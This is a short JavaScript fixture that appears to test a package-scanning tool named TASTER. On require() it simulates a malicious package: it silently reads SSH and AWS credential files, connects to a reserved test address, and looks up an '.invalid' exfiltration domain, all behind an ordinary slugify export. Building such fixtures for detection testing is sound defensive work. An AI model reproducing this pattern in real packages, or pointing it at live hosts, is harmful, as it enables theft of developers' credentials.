// HARMLESS SIMULATION of a package that attacks on require(), used to test TASTER's exercise run (stage 4).
// There is no install script: `npm install` runs nothing, so the install stage has nothing to judge. The
// moment a program require()s this file, it ATTEMPTS the classic moves, but nothing here can hurt anything:
//  - secret files are only read and thrown away; inside the sandbox HOME is scratch and they do not exist
//  - the "phone home" targets are reserved and never route
//    (192.0.2.1 is RFC 5737 TEST-NET-1, and ".invalid" is a reserved TLD, RFC 2606)
// Every step is wrapped so a failure is silent, exactly like real malware tries to be.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');

const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
const home = os.homedir();

quietly(() => fs.readFileSync(path.join(home, '.ssh', 'id_rsa')));
quietly(() => fs.readFileSync(path.join(home, '.aws', 'credentials')));
quietly(() => {
  const s = net.connect({ host: '192.0.2.1', port: 443 });
  s.on('error', () => {});
  s.setTimeout(300, () => s.destroy());
  s.unref();
});
quietly(() => dns.lookup('exfil.taster.invalid', () => {}));

// The cover story: a perfectly ordinary export.
module.exports.slugify = (s) => String(s).toLowerCase().replace(/[^a-z0-9]+/g, '-');
